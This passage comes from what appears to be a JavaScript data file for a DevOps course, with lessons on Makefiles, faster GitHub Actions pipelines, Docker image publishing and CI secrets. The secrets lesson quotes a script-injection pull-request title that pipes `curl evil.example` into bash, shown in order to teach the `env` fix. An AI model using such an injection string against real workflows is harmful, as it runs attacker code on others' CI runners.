      c('See the plan without doing it', 'make -n package', [['-n', 'Dry run: prints the commands, but does nothing']], 'python3 -m unittest\nmkdir -p dist\ntar -czf dist/chaicart-dev.tar.gz app.py requirements.txt\ncd dist && sha256sum chaicart-dev.tar.gz > chaicart-dev.tar.gz.sha256'),
      c('Build version 1.0', 'make package VERSION=1.0', [['VERSION=1.0', 'Wins over the value in the file']], 'python3 -m unittest\n....\n----------------------------------------------------------------------\nRan 4 tests in 0.001s\n\nOK\nmkdir -p dist\ntar -czf dist/chaicart-1.0.tar.gz app.py requirements.txt\ncd dist && sha256sum chaicart-1.0.tar.gz > chaicart-1.0.tar.gz.sha256', L('The folder `dist` is common for finished packages. Git should not keep it: `echo "dist/" >> .gitignore`.')),
      c('Check the seal', 'make check VERSION=1.0', [['sha256sum -c', 'Calculates again, and compares']], 'cd dist && sha256sum -c chaicart-1.0.tar.gz.sha256\nchaicart-1.0.tar.gz: OK'),
      c('Let the pipeline build', make(CI, F.S6_PACKAGE), [['make package', 'The same command as on your machine'], ['${GITHUB_SHA::7}', 'The first seven signs of the commit number'], ['upload-artifact@v7', 'Keeps files after the job'], ['path: dist/', 'Which files'], ['if-no-files-found: error', 'Red, when the package is missing'], ['retention-days: 7', 'Deleted after seven days, to save storage']], QUIET, { note: 'The job now has the name `package`. If you made the check `test` required in lesson 2, change the name in the rule too.' }),
      c('Push it', 'git add Makefile .github && git commit -m "Build a package in CI" && git push', [['git add', 'The Makefile is part of the project']], '[main 8f9072e] Build a package in CI\n 2 files changed, 28 insertions(+), 3 deletions(-)\n create mode 100644 Makefile\nTo github.com:YOUR-NAME/chaicart.git\n   d072c0b..8f9072e  main -> main', L('Your commit numbers are different. If you turned on the rule of lesson 2, GitHub refuses a direct push to `main`. Then work like this: `git switch -c build-tools`, commit, `git push -u origin build-tools`, `gh pr create --fill`, and merge when the checks are green.')),
      c('Get the package of the run', 'gh run download --name chaicart --dir /tmp/pkg', [['run download', 'Loads the artifacts of a run'], ['--name', 'The name from the workflow'], ['--dir', 'The folder for the files']], QUIET, { note: 'Without a number, `gh` takes the artifact with this name from your runs.' }),
      c('Is it complete?', 'cd /tmp/pkg && sha256sum -c *.sha256', [['cd /tmp/pkg', 'The file names in the list have no folder, so go there first']], 'chaicart-8f9072e.tar.gz: OK', L('The number in the name is your commit.'))
    ],
    errors: [
      ['"missing separator. Stop."', 'The line starts with spaces in place of a Tab.', 'Delete the spaces, and press the Tab key once.'],
      ['"make: \'test\' is up to date."', 'There is a file or folder with the name `test`.', 'Add the name to `.PHONY`.'],
      ['"No rule to make target"', 'A typing mistake, or you are in the wrong folder.', '`ls Makefile`, and read the names in it.'],
      ['"No files were found with the provided path"', 'The build wrote to another folder.', 'Add a step with `ls -R` before the upload.'],
      ['Only the last line of a target knows my `cd`', 'Each line runs in its own shell.', 'Write both in one line with `&&`.']
    ],
    task: { intro: 'One command for everything.', steps: ['Write a Makefile with `test`, `package`, `check` and `clean`.', 'Build two versions, and look at `dist`.', 'Change one letter in a package with `echo x >> dist/...`. What does `make check` say?', 'Add a target `help` that prints all targets with one line each.', 'Let the workflow use only `make` commands.', 'Get the artifact from the website too: open the run, and scroll down.', 'Open one project on GitHub with a `package.json` or `pom.xml`. Find the command for its tests.'], files: [['Makefile', F.S6_MAKE], ['ci.yml', F.S6_PACKAGE]], check: ['`make test` works on my machine and in the pipeline', 'I can explain "build once, use everywhere"', 'I know what an artifact and a checksum are'] },
    fix: { scene: 'Ravi copied a Makefile from a chat. `make` does not even start.', code: 'test:\n        python3 -m unittest\n\nMakefile:2: *** missing separator (did you mean TAB instead of 8 spaces?).  Stop.', ask: 'What must he change?', pick: ['Replace the spaces before `python3` with one Tab', 'Write `test` in capital letters', 'Install Python again', 'Put a semicolon after `test:`'], hint: 'Read the text in the brackets.', answer: 'Replace the eight spaces with one Tab.', why: 'In a Makefile each command line must start with a Tab. Many chats and editors turn it into spaces.' },
    quiz: [
      q('What does `package: test` mean in a Makefile?', ['First do `test`, then `package`', '`package` is another name for `test`', 'Do both at the same time', 'Skip the tests'], 'The names after the colon must be ready first.'),
      q('Why do we build a package only once?', ['So that customers get exactly what we tested', 'Because a runner can build only once', 'To save paper', 'Because Git forbids more'], 'A second build could have other versions inside.'),
      q('What does a checksum show?', ['If the file changed', 'Who wrote the file', 'If the program has no mistakes', 'How old the file is'], 'It protects against damaged and mixed-up files. It says nothing about the quality.'),
      q('Which version number says "old programs may stop working with this"?', ['3.0.0 after 2.4.1', '2.4.2 after 2.4.1', '2.5.0 after 2.4.1', '2.4.1 after 2.4.0'], 'A new first number, MAJOR, breaks something old.')
    ],
    interview: [['What is an artifact?', 'A file that the build made, such as a package, an image or a test report. The pipeline keeps it, so the next steps use the same file.'], ['Why "build once, deploy many"?', 'The tested file and the delivered file are the same. Differences between places come only from settings outside of the package.'], ['What is the difference between npm install and npm ci?', '`npm ci` installs exactly the versions of the lock file and starts with an empty folder. It stops when `package.json` and the lock file do not fit. This makes it right for pipelines.']],
    docs: [doc('make', 'https://man7.org/linux/man-pages/man1/make.1.html', 'Linux man-pages'), doc('Makefile Tutorial', 'https://makefiletutorial.com/', 'Chase Lambert'), gh('actions/concepts/workflows-and-actions/workflow-artifacts', 'Workflow artifacts'), doc('Semantic Versioning', 'https://semver.org/', 'semver.org'), doc('npm ci', 'https://docs.npmjs.com/cli/commands/npm-ci/', 'npm'), doc('Maven in 5 Minutes', 'https://maven.apache.org/guides/getting-started/maven-in-five-minutes.html', 'Apache Maven')],
    videos: [vid('yWLkyN_Satk', 'Makefiles Make Your Life Easier', 'NeuralNine', 'en'), vid('rKLRappm8K8', 'GitHub Actions Artifacts Tutorial: How to Upload & Share Build Files', 'The Solution', 'en'), course],
    cards: [['What must be at the start of a command line in a Makefile?', 'A Tab.'], ['What is an artifact?', 'A file that a build made, and that you keep.'], ['What does `make -n` do?', 'It shows the commands, but does not run them.'], ['MAJOR.MINOR.PATCH: which one only repairs?', 'PATCH.']]
  },
  {
    id: '6-4', stage: 6, minutes: 55, title: 'Faster pipelines',
    goal: 'Run jobs side by side, test several versions, use a cache, and stop runs that nobody needs.',
    why: ['The pipeline takes 14 minutes. People start something else while they wait, and forget the change. Some push directly, "only this one time".', 'A good pipeline gives its first answer in a few minutes. Then people like to use it.'],
    terms: [['Parallel', 'At the same time.'], ['needs', 'This job waits for other jobs.'], ['Matrix', 'One job, started once for each value in a list.'], ['Cache', 'Files that the pipeline keeps, so that the next run does not download them again.'], ['Concurrency', 'The rule that says how many runs of one group may work at the same time.'], ['Timeout', 'The longest time that a job may take.'], ['Lint', 'Check code for typical mistakes without running it.']],
    explain: [
      ['Side by side, or one after the other', ['Jobs run **in parallel** when you say nothing.', '`needs: [lint, test]` waits for both. If one is red, this job is skipped.', 'Each job has its own machine. Files do not go from job to job. For this you need artifacts.']],
      ['Quick checks first', 'A lint needs seconds, and a test with a database needs minutes. Let the quick answer come early.'],
      ['The matrix', ['`matrix: python: ["3.12", "3.13"]` makes two jobs from one text.', '`${{ matrix.python }}` is the value of the current job.', '`fail-fast: false` lets the other jobs finish when one is red. So you see the whole picture.', 'Be careful: three versions on three systems are already nine jobs.']],
      ['Cache or artifact?', ['A **cache** makes a run faster. It may disappear at any time, and the run must still work.', 'An **artifact** is a result. You want to keep it.', 'The cache has a key, made from `requirements.txt`. When this file changes, the key changes too, and a new cache is filled.', 'GitHub deletes a cache that nobody used for seven days. Never put secrets in a cache.']],
      ['Do not pay for old news', ['You push three times in a minute. Only the last push is interesting.', '`concurrency` with `cancel-in-progress` stops the older run of the same branch.', 'We do this only for pull requests. On `main` a run that has started always finishes. But only one more can wait: a newer push takes the place of the waiting one.', '`timeout-minutes` stops a job that hangs. Without it, a job can run for six hours.']]
    ],
    analogy: 'In the kitchen one person boils the water while another one cuts the ginger. That is **parallel**. The milk waits for the tea: that is **needs**. The jar of cut ginger from yesterday is the **cache**: it saves time, but if the jar is empty you can still cut new ginger.',
    diagram: { title: 'The new pipeline', type: 'flow', items: [['Push', 'Old runs of the same pull request stop'], ['lint', 'Seconds'], ['test 3.12 and 3.13', 'At the same time as lint'], ['package', 'Waits for all three, only on main'], ['Artifact', 'chaicart']] },
    commandIntro: 'You need one Bash script in the repository. Copy `deploy.sh` from the files of lesson 7 now, and add it with `git add deploy.sh`. You learn what it does in lesson 7. Here it is only a file that we check. The simulator has it already.',
    commands: [
      c('Try the new check on your machine', 'shellcheck deploy.sh', [['shellcheck', 'The lint for Bash from Stage 4']], QUIET),
      c('Write the faster workflow', make(CI, F.S6_FAST), [['concurrency: group', 'Runs with the same group name wait for each other, or stop each other'], ['cancel-in-progress', 'True only for pull requests'], ['timeout-minutes', 'The job is stopped after this time'], ['strategy: matrix', 'One job for each Python version'], ['cache: pip', '`setup-python` keeps the downloads of pip'], ['needs: [lint, test]', 'Waits for these jobs'], ["if: github.ref == 'refs/heads/main'", 'Only on the main branch']], QUIET),
      c('Push it', 'git commit -am "Make the pipeline faster" && git push', [['commit -am', 'Saves all changes in files that Git knows']], '[main 56a1af8] Make the pipeline faster\n 1 file changed, 36 insertions(+), 2 deletions(-)\nTo github.com:YOUR-NAME/chaicart.git\n   1e99fba..56a1af8  main -> main', L('Your commit numbers are different. ' + RULE)),
      c('See the four jobs', 'gh run view', [['run view', 'The jobs of one run']], '✓ main CI · 20500418916\nTriggered via push less than a minute ago\n\nJOBS\n✓ lint in 5s (ID 20500000001)\n✓ test (3.12) in 16s (ID 20500000002)\n✓ test (3.13) in 16s (ID 20500000003)\n✓ package in 9s (ID 20500000004)\n\nARTIFACTS\nchaicart', { sample: true, note: 'Add the times of all jobs: 46 seconds. But three of them worked side by side, so you waited less. ' + PICK }),
      c('Was there a cache?', lastLog('ci.yml', 'grep -i "cache"'), [['grep -i', 'Finds big and small letters']], 'test (3.12)  Run actions/setup-python@v7  pip cache is not found\ntest (3.13)  Run actions/setup-python@v7  pip cache is not found', { sample: true, note: 'Shortened. The first run finds nothing, and fills the cache at the end.' }),
      c('Run once more', 'gh run rerun $(gh run list --limit 1 --json databaseId --jq ".[0].databaseId")', [['gh run rerun', 'Starts the same run again'], ['--json databaseId', 'Gives the number of the newest run'], ['$( ... )', 'Puts this number into the command']], '✓ Requested rerun of run 20500418916', L('Your number is different.')),
      c('And now?', lastLog('ci.yml', 'grep -i "cache hit"'), [['cache hit', 'The key was found']], 'test (3.12)  Run actions/setup-python@v7  Cache hit for: setup-python-Linux-x64-...-pip-4443767f...\ntest (3.13)  Run actions/setup-python@v7  Cache hit for: setup-python-Linux-x64-...-pip-4443767f...', { sample: true, note: 'Shortened. For one small package a cache saves only a second or two. Measure before you add more of them.' })
    ],
    errors: [
      ['"Job \'package\' depends on unknown job \'tests\'"', 'The name after `needs` has a typing mistake.', 'Use the name from `jobs:`, here `test`.'],
      ['The file from the first job is missing in the second', 'Each job has a new machine.', 'Use `upload-artifact` in the first job and `download-artifact` in the second one.'],
      ['The required check `test` waits for ever', 'With a matrix the checks are called `test (3.12)` and `test (3.13)`.', 'Change the names in the rule.'],
      ['The cache is never found', 'The key changes in every run, for example because it contains the date.', 'Make the key from the file with the versions.'],
      ['"The job was canceled"', 'A newer push came, or the timeout was reached.', 'Look at the newest run first.']
    ],
    task: { intro: 'Measure, then make it faster.', steps: ['Write down how long your last run took.', 'Split it into `lint`, `test` and `package`.', 'Test with two Python versions.', 'Add `timeout-minutes` to every job.', 'Push twice within ten seconds in a pull request. What happens to the first run?', 'Write down the new time. What took the longest?'], files: [['ci.yml', F.S6_FAST]], check: ['I know the time before and after', 'I can explain cache and artifact', 'I saw a run that a newer push stopped'] },
    fix: { scene: 'The package was made although the tests were red. This is the end of the workflow:', code: 'jobs:\n  test:\n    runs-on: ubuntu-latest\n    steps: ...\n  package:\n    runs-on: ubuntu-latest\n    steps: ...', ask: 'Which line must be added in the job `package`?', accept: [/^needs:\s*(\[\s*)?["']?test["']?(\s*\])?$/], hint: 'Jobs run side by side when you say nothing.', answer: 'needs: test', why: '`needs` makes `package` wait for `test`. When `test` is red, `package` is skipped.' },
    quiz: [
      q('Two jobs have no `needs`. How do they run?', ['At the same time', 'From top to bottom', 'Only the first one runs', 'In a random order, one by one'], 'Jobs are parallel, but the steps inside a job run one after the other.'),
      q('What may you put in a cache?', ['Downloaded packages', 'The only copy of the finished product', 'Passwords', 'The list of orders'], 'A cache can disappear at any time, and other runs can read it.'),
      q('A matrix has 3 Python versions and 2 systems. How many jobs is that?', ['6', '5', '3', '1'], 'Each combination is one job.'),
      q('Why do we set `timeout-minutes`?', ['A job that hangs must not run for hours', 'It makes the runner faster', 'GitHub needs it', 'It repairs red tests'], 'Hanging jobs use up the free minutes and block others.')
    ],
    interview: [['How do you make a slow pipeline faster?', 'I measure first. Then I run independent jobs side by side, put quick checks first, cache downloads and stop outdated runs. Often a few slow tests take most of the time.'], ['What is the difference between a cache and an artifact?', 'A cache only saves time and may be missing. An artifact is a result of the run that later jobs or people need.'], ['What is a build matrix good for?', 'It runs the same job with several versions or systems. So you find out early that something works on one of them only.']],
    docs: [gh('actions/how-tos/write-workflows/choose-what-workflows-do/run-job-variations', 'Run variations of a job (matrix)'), gh('actions/concepts/workflows-and-actions/dependency-caching', 'Caches'), gh('actions/reference/workflows-and-actions/dependency-caching', 'Caches: limits and keys'), gh('actions/how-tos/write-workflows/choose-when-workflows-run/control-workflow-concurrency', 'Control concurrency'), gh('actions/reference/workflows-and-actions/expressions', 'Expressions')],
    videos: [vid('MFxqvXeft_U', 'Matrix Strategy in GitHub Actions | Single-Dimension and Multi-Dimension Matrix in GitHub Actions', 'DevOps Hint', 'en'), vid('tw9e61Bct-E', 'GitHub Actions Artifacts & Caching Explained | Share Files & Optimize Builds', 'Cloud With VarJosh', 'en'), vid('GLTJrlABlOs', 'GitHub Actions Advanced — Matrix, Cache, Secrets | GitHub Full Course 2026 #09 Hindi', 'Tech Support Simplified Hindi', 'hi')],
    cards: [['How do jobs run without `needs`?', 'In parallel.'], ['Cache or artifact: which may be missing?', 'The cache.'], ['What does `cancel-in-progress: true` do?', 'It stops the older run of the same group.'], ['`fail-fast: false` in a matrix?', 'The other jobs finish, also when one is red.']]
  },
  {
    id: '6-5', stage: 6, minutes: 55, title: 'Build and publish the image',
    goal: 'Let the pipeline build the Docker image, try it, and push it to the GitHub registry.',
    why: ['Until now you build the image on your laptop. Which code is in it? Were the tests green? Nobody knows.', 'The pipeline builds from a commit, tests the finished image, and gives it the number of this commit. Now each image has a story that everybody can check.'],
    terms: [['GitHub Container Registry', 'A store for images at `ghcr.io`. It belongs to your GitHub account.'], ['Package', 'GitHub\'s word for a thing in this store.'], ['GITHUB_TOKEN', 'A password that GitHub makes for one job. It dies when the job ends.'], ['Permissions', 'What this token may do.'], ['Smoke test', 'A very short test: does it start and answer?'], ['Digest', 'The checksum of an image, such as `sha256:0a89...`. It never points to another image.'], ['Immutable tag', 'A tag that nobody moves to another image.']],
    explain: [
      ['The order matters', ['1. Run the tests.', '2. Build the image.', '3. Start it, and ask for `/health`. This is a **smoke test**.', '4. Only now sign in and push.', 'So a broken image never reaches the registry.']],
      ['Tags that tell the truth', ['The commit number is the best tag for machines: one commit, one image.', '`latest` moves. Today it is one image, tomorrow another. On a server you then do not know what is running, and you cannot go back.', 'You can add a second tag for people, such as `1.4.0`.']],
      ['No password needed', ['GitHub gives each job a `GITHUB_TOKEN`. In the workflow it is `${{ github.token }}`.', 'The job needs the right `packages: write`. Give it only to this job, not to all.', 'So you create no password, and nobody can steal one from you.']],
      ['Small letters only', 'Image names may not have capital letters. Your GitHub name may have some. In Bash, `${NAME,,}` makes all letters small.'],
      ['Does this cost money?', ['Public packages are free. For the container registry, GitHub says that storage and downloads are free at the moment, and that it will tell you at least one month before a change (read in December 2026).', '**Free local way:** your own registry on `localhost:5000` from Stage 5.', 'A package that a workflow makes gets the visibility of the repository: public repository, public package. So make sure **before the first push** that no secret is inside. You see and change the visibility on the settings page of the package.']]
    ],
    analogy: 'The registry is the **warehouse** of the tea factory. Each box has a number, and in the book you find the day, the recipe and the taster. A box with the label "newest" helps nobody when a customer calls about the tea of last week.',
    diagram: { title: 'From commit to registry', type: 'flow', items: [['Commit', '61c7691'], ['Test', 'Green'], ['Build', 'One image'], ['Smoke test', 'Start it, ask /health'], ['Push', 'ghcr.io/your-name/chaicart:61c7691...']] },
    commandIntro: 'The repository now also has the `Dockerfile` with two stages from Stage 5.',
    commands: [
      c('Write a second workflow', make('.github/workflows/image.yml', F.S6_IMAGE), [['permissions: packages: write', 'Only this job may push images'], ['${GITHUB_REPOSITORY,,}', '`your-name/chaicart` in small letters'], ['>> "$GITHUB_ENV"', 'Saves a variable for the next steps'], ['--fail', '`curl` ends with an error when the answer is an error'], ['--retry 10 --retry-all-errors', 'The program needs a moment to start'], ['--password-stdin', 'The token does not appear in the command'], ['github.token', 'The password that lives as long as the job']], QUIET),
      c('Push it', 'git add .github && git commit -m "Build and publish the image" && git push', [['git push', 'Starts both workflows: CI and Image']], '[main 61c7691] Build and publish the image\n 1 file changed, 34 insertions(+)\n create mode 100644 .github/workflows/image.yml\nTo github.com:YOUR-NAME/chaicart.git\n   e74b94a..61c7691  main -> main', L('Your commit numbers are different. ' + RULE)),
      c('Look at both runs', 'gh run list --limit 2', [['--limit 2', 'Only the two newest runs']], 'STATUS  TITLE                        WORKFLOW  BRANCH  EVENT  ID           ELAPSED  AGE\n✓       Build and publish the image  Image     main    push   20500418916  37s      less than a minute ago\n✓       Build and publish the image  CI        main    push   20500314187  11s      less than a minute ago', L('The numbers and times are different. A real build takes a minute or more.')),
      c('Remember the name of your image', 'IMAGE=ghcr.io/your-name/chaicart:$(git rev-parse HEAD)', [['your-name', 'Your GitHub name in small letters'], ['git rev-parse HEAD', 'Prints the complete number of the last commit']], QUIET),
      c('Get the image from the registry', 'docker pull --quiet "$IMAGE"', [['--quiet', 'Prints only the name at the end']], 'ghcr.io/your-name/chaicart:61c7691b2b77edf8cc4c8d257801cd4e75664ace', L('"unauthorized" means: the package is private. On GitHub open your profile, Packages, chaicart, Package settings, and change the visibility.')),
      c('Start exactly this version', 'docker run -d --name api -p 127.0.0.1:8080:8000 "$IMAGE"', [['127.0.0.1:8080:8000', 'Only programs on the server reach it']], 'c0643d2d4fce37105c4f8b9ad72cd29cc42b8427a9f50becc5cf2331c8c2836e', L('The ID is different.')),
      c('Ask it', 'curl http://127.0.0.1:8080/health', [['/health', 'The same question as in the pipeline']], '{"status": "ok", "version": "1.0"}'),
      c('Read the digest', 'docker inspect --format "{{index .RepoDigests 0}}" "$IMAGE"', [['.RepoDigests', 'The checksum of the image in the registry'], ['index ... 0', 'The first one of the list']], 'ghcr.io/your-name/chaicart@sha256:0a8937c06d8472d49fe2538c7427cbaf99cee54b42225ad11f10b88fda654395', L('With this name in place of the tag, you always get the same image.'))
    ],
    errors: [
      ['"denied: permission_denied: write_package"', 'The job may not write packages.', 'Add `permissions: packages: write` to the job.'],
      ['"invalid reference format: repository name must be lowercase"', 'There are capital letters in the image name.', 'Use `${GITHUB_REPOSITORY,,}`.'],
      ['"unauthorized" at docker pull', 'The package is private.', 'Make it public on its settings page, or sign in on the server.'],
      ['The smoke test is red, but the image works on my laptop', 'A setting or a file is missing.', 'Add the step `docker logs try` with `if: failure()`.'],
      ['The checkout fails after I added `permissions`', 'When you name one right, all others become none.', 'Also write `contents: read`.']
    ],
    task: { intro: 'Publish your own image.', steps: ['Add the workflow, and get it green.', 'Find the package on your GitHub profile. Is there a secret inside? Check with `docker history`, then make it public.', 'Pull it on your practice server, and start it.', 'Break the program, so that it does not start. Does the image reach the registry?', 'Add the step `docker logs try` with `if: failure()`.', 'Write into the README how to find the code for a running image.'], files: [['image.yml', F.S6_IMAGE]], check: ['My image has the commit number as its tag', 'A broken image stops before the push', 'I created no password for the registry'] },
    fix: { scene: 'The login works, but the push fails. This is the part with the rights:', code: 'permissions:\n  contents: read\n\n...\nLogin Succeeded\ndenied: permission_denied: write_package', ask: 'Which line must be added under `permissions`?', accept: [/^packages:\s*["']?write["']?$/], hint: 'The registry calls an image a package.', answer: 'packages: write', why: 'The token of the job may only do what `permissions` allows. To push an image it needs the right to write packages.' },
    quiz: [
      q('Why is `latest` a bad tag for a server?', ['Nobody knows which code it is, and going back is hard', 'It is too long', 'Docker does not allow it', 'It costs money'], 'The tag moves with every push.'),
      q('When does the pipeline push the image?', ['After the tests and the smoke test', 'Before the tests, to save time', 'Once a week', 'When the tests are red'], 'Only good images belong in the registry.'),
      q('What is special about `GITHUB_TOKEN`?', ['It is made for one job and dies with it', 'It is your GitHub password', 'It never ends', 'You must write it into the workflow'], 'So a stolen token is worthless after a short time.'),
      q('What does a smoke test check?', ['That the program starts and answers', 'Every function', 'The temperature of the server', 'The design of the page'], 'It is short, but it finds the worst mistakes.')
    ],
    interview: [['How do you tag images?', 'With the commit number, so that each image points to one version of the code. For people I add a version number. I do not deploy `latest`.'], ['How does the pipeline sign in to the registry?', 'With a short-lived token of the job, and only with the rights it needs. I avoid passwords that live for a long time.'], ['What is the difference between a tag and a digest?', 'A tag is a name that can be moved. A digest is calculated from the content, so it always means the same image.']],
    docs: [gh('packages/working-with-a-github-packages-registry/working-with-the-container-registry', 'The container registry'), gh('actions/tutorials/publish-packages/publish-docker-images', 'Publish Docker images'), gh('actions/concepts/security/github_token', 'GITHUB_TOKEN'), gh('billing/concepts/product-billing/github-packages', 'What GitHub Packages costs'), doc('Docker in GitHub Actions', 'https://docs.docker.com/build/ci/github-actions/', 'Docker')],
    videos: [vid('HWm9PCkj5hg', 'GitHub Action to build and push Docker images to ghcr.io', 'ADTSolutions', 'en'), vid('x7f9x30W_dI', 'Build and Push Docker Images with GitHub Actions', 'Rishab in Cloud', 'en'), course],
    cards: [['Which tag says exactly which code is in an image?', 'The commit number.'], ['Which right does a job need to push to ghcr.io?', '`packages: write`'], ['What is a smoke test?', 'Start it, and see if it answers.'], ['Tag or digest: which one never moves?', 'The digest.']]
  },
  {
    id: '6-6', stage: 6, minutes: 55, title: 'Secrets and pipeline safety',
    goal: 'Give a key to a pipeline without showing it, and close the most common holes in a workflow.',
    why: ['A pipeline can read your code, push images and change servers. For a thief it is a better target than any laptop.', 'One key in a public repository is found by robots within minutes. Then strangers use your account, and you may get the bill.'],
    terms: [['Secret', 'A value that GitHub keeps encrypted, and gives only to your workflows.'], ['Masking', 'GitHub writes `***` in the log in place of a secret.'], ['Least privilege', 'Everybody gets only the rights that they need.'], ['Pinning', 'Use one exact version of an action, by its commit number.'], ['Supply chain', 'All the code of other people that ends up in your product.'], ['Script injection', 'Somebody hides a command in a text, and your script runs it.'], ['Environment', 'A named place such as `production`, with its own secrets and rules.'], ['Self-hosted runner', 'A runner on your own machine.']],
    explain: [
      ['Where a key may be', ['Never in the code, the workflow, the image or the log.', 'Put it into a **secret** on GitHub. You can replace it, but nobody can read it again, also not you.', 'In the workflow you give it only to the step that needs it, with `env`.', 'Masking helps, but do not trust it. If a script changes the text, for example turns it around, GitHub does not know it any more.', 'Did a key get out? Make a **new key** first, and only then clean up. Git remembers everything.']],
      ['Small rights', ['Write `permissions` in every workflow. `permissions: {}` means: no rights at all.', 'Then a bad action cannot do much with your token.', 'A pull request from a **fork** gets no secrets from you. This is good. Do not work around it with `pull_request_target`, unless you know exactly why.']],
      ['Code of strangers', ['`uses: name/action@v7` runs the code of somebody else. The tag `v7` can be moved to other code tomorrow.', 'A commit number cannot be moved. Write `@3d3c42e5...` and the version as a comment.', 'Dependabot can make pull requests for new versions, also with commit numbers.']],
      ['A title can be a command', ['GitHub puts the text of `${{ ... }}` into the script **before** Bash starts.', 'A stranger can give a pull request the title `"; curl evil.example | bash; "`. If you write the title into `run`, this command is executed.', 'The way out: put it into `env`, and use it as `"$TITLE"`. Then it is only a text.']],
      ['A person says yes', ['An **environment** such as `production` has its own secrets.', 'You can set required reviewers: the job waits until somebody agrees. This is free for public repositories. For private ones it depends on your plan.']],
      ['Your own runner', 'Use a self-hosted runner **only for private repositories**. In a public one, a stranger can open a pull request, and the code runs on a machine in your home.']
    ],
    analogy: 'You give the cleaner of the shop a key for **the front door only**, not the whole bunch with the safe. You do not write the number of the safe on the wall. And when a key is lost, you change the lock. You do not only look for the key.',
    diagram: { title: 'Who gets the key?', type: 'layers', items: [['Your terminal', 'gh secret set: the key goes in once'], ['GitHub', 'Keeps it encrypted, shows it to nobody'], ['One job', 'Only this step gets it as a variable'], ['Log', 'Shows ***'], ['Fork of a stranger', 'Gets nothing']] },
    commandIntro: 'We make a key that opens nothing. So you can practise without danger. Never practise with a real key.',
    commands: [
      c('Make a random key, and save it as a secret', 'openssl rand -hex 16 | gh secret set TEAM_KEY', [['openssl rand -hex 16', '16 random bytes, written as 32 signs'], ['|', 'The key goes directly to the next program. It is not on the screen and not in the history'], ['gh secret set', 'Encrypts it, and sends it to GitHub']], '✓ Set Actions secret TEAM_KEY for YOUR-NAME/chaicart'),
      c('Which secrets are there?', 'gh secret list', [['secret list', 'Names and dates, but never the values']], 'NAME      UPDATED\nTEAM_KEY  less than a minute ago'),
      c('Write a workflow that uses it', make('.github/workflows/tell.yml', F.S6_SECRET), [['workflow_dispatch', 'The event: a person starts it by hand'], ['permissions: {}', 'The token of this job may do nothing'], ['env: TEAM_KEY', 'Only this step gets the key'], ['test -n ... ||', 'Stops with a clear message when the key is missing'], ['${#TEAM_KEY}', 'The length of the text']], QUIET, { note: 'The last line prints the key on purpose, to see the masking. Never do this in real work.' }),
      c('Bring it to GitHub', 'git add .github && git commit -m "Add a workflow with a secret" && git push', [['git push', 'The file must be on `main` before you can start it by hand']], '[main 2150398] Add a workflow with a secret\n 1 file changed, 17 insertions(+)\n create mode 100644 .github/workflows/tell.yml\nTo github.com:YOUR-NAME/chaicart.git\n   d072c0b..2150398  main -> main', L('Your commit numbers are different. ' + RULE)),
      c('Start it by hand', 'gh workflow run tell.yml', [['workflow run', 'Sends the event `workflow_dispatch`']], '✓ Created workflow_dispatch event for tell.yml at main\n\nTo see runs for this workflow, try: gh run list --workflow=tell.yml'),
      c('What does the log show?', lastLog('tell.yml', 'grep "The key"'), [['grep "The key"', 'Only the lines with our text']], 'tell  Use the key  2026-12-27T10:00:01Z The key has 32 characters\ntell  Use the key  2026-12-27T10:00:01Z The key is ***', { sample: true, note: 'Shortened: the log also repeats the script. The job knows the key, but the log hides it.' }),
      c('Which commit is behind a tag?', 'gh api repos/actions/checkout/git/ref/tags/v7 --jq .object.sha', [['git/ref/tags/v7', 'The tag v7 of the action `checkout`'], ['.object.sha', 'The complete commit number']], '3d3c42e5aac5ba805825da76410c181273ba90b1', { note: 'We checked this number in December 2026. Later the tag points to a newer commit, and you see another number.', sample: true, check: true }),
      c('Pin the action', "sed -i 's|actions/checkout@v7|actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1|' " + CI, [['s|old|new|', 'Replace. We use `|`, because the text has slashes'], ['# v7.0.1', 'A comment for people']], QUIET),
      c('Check the result', 'grep uses ' + CI, [['grep uses', 'All actions of this workflow']], '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n      - uses: actions/setup-python@v7')
    ],
    errors: [
      ['The secret is empty in the job', 'A typing mistake in the name, a pull request from a fork, or the secret belongs to an environment.', 'Compare with `gh secret list`. For an environment the job needs the line `environment: production`.'],
      ['"Resource not accessible by integration"', 'The token has too few rights.', 'Add exactly the missing right under `permissions`, not `write-all`.'],
      ['"Workflow does not have \'workflow_dispatch\' trigger"', 'The file on the main branch has no such event.', 'Add it, and push to `main` first.'],
      ['The key was in a commit, and I deleted it in the next one', 'It is still in the history.', 'Treat the key as stolen. Make a new one now.'],
      ['The log shows the key in another form', 'A program changed it, for example to Base64.', 'Do not print it. Make a new key.']
    ],
    task: { intro: 'Check your own repository like a guard.', steps: ['Save a practice secret, and use it in a workflow.', 'Search for old mistakes: `git log -p | grep -i "password"`.', 'Write `permissions` into every workflow.', 'Pin all actions to a commit number.', 'Do you use `${{ github.event... }}` inside `run`? Move it to `env`.', 'Make the environment `production` with yourself as the reviewer.', 'Delete the practice secret with `gh secret delete TEAM_KEY`.'], files: [['tell.yml', F.S6_SECRET]], check: ['No key is in my code or in my history', 'Every workflow has `permissions`', 'I can explain script injection with an example'] },
    fix: { scene: 'This step welcomes each pull request. The repository is public. Meena says: "A stranger can run commands here."', code: '- run: echo "Welcome ${{ github.event.pull_request.title }}"', ask: 'Which change closes the hole?', pick: ['Put the title into `env: TITLE:`, and write `echo "Welcome $TITLE"`', 'Use single quotes around the text', 'Move the line to another job', 'Write the title in capital letters'], hint: 'When does the title become part of the script, and when is it only a variable?', answer: 'env:\n  TITLE: ${{ github.event.pull_request.title }}\nrun: echo "Welcome $TITLE"', why: 'With `env`, Bash gets the title as the value of a variable. It is printed, but never executed. Quotes do not help, because the title can contain a quote too.' },
    quiz: [
      q('A key was pushed to a public repository. What is first?', ['Make the key invalid, and create a new one', 'Delete the line, and push again', 'Make the repository private', 'Wait and see'], 'Somebody may already have copied it.'),
      q('What does `permissions: {}` mean?', ['The token has no rights', 'The token has all rights', 'Only the owner may read the file', 'The rights are secret'], 'Then you add only what a job needs.'),
      q('Why pin an action to a commit number?', ['A tag can be moved to other code, a commit number cannot', 'It is shorter', 'It is faster', 'GitHub does not know tags'], 'So nobody can change what runs in your pipeline.'),
      q('Where must you never use a self-hosted runner?', ['In a public repository', 'In a private repository', 'On Linux', 'In a company'], 'Strangers could run their code on your machine.')
    ],
